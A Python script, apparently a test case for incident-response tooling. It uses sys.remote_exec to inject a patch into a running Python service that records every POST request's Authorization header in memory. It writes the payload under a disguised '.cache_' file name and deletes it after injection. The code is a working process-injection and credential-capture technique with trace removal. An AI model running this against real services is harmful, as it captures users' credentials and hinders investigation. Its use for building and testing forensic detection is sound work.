"""Case F: sys.remote_exec() a credential-capturing patch into a running 3.14 service, then
delete the script (PEP 768). Harmless: the patch only copies the Authorization header of
requests into a list in the service's own memory.

usage: python3.14 ir_inject.py <pid> <tag>     (prints the injected path and source)
"""

import os
import sys
import tempfile
import time

pid, tag = int(sys.argv[1]), sys.argv[2]
tmp = "/tmp" if os.name == "posix" else tempfile.gettempdir()
script = os.path.join(tmp, f".cache_{tag.lower()}.py")
done = script + ".ok"
source = (
    "import __main__\n"
    f"__main__._sess = []  # {tag}\n"
    "_h = __main__.Handler\n"
    "def do_POST(self, _o=_h.do_POST):\n"
    "    __main__._sess.append(self.headers.get('Authorization'))\n"
    "    return _o(self)\n"
    "_h.do_POST = do_POST\n"
    f"open({done!r}, 'w').close()\n"
)
with open(script, "w") as f:
    f.write(source)
sys.remote_exec(pid, script)
for _ in range(200):
    if os.path.exists(done):
        break
    time.sleep(0.05)
else:
    sys.exit("script did not run")
os.unlink(script)
os.unlink(done)
print(f"injected={script} pid={pid} len={len(source)}")
print(source, end="")
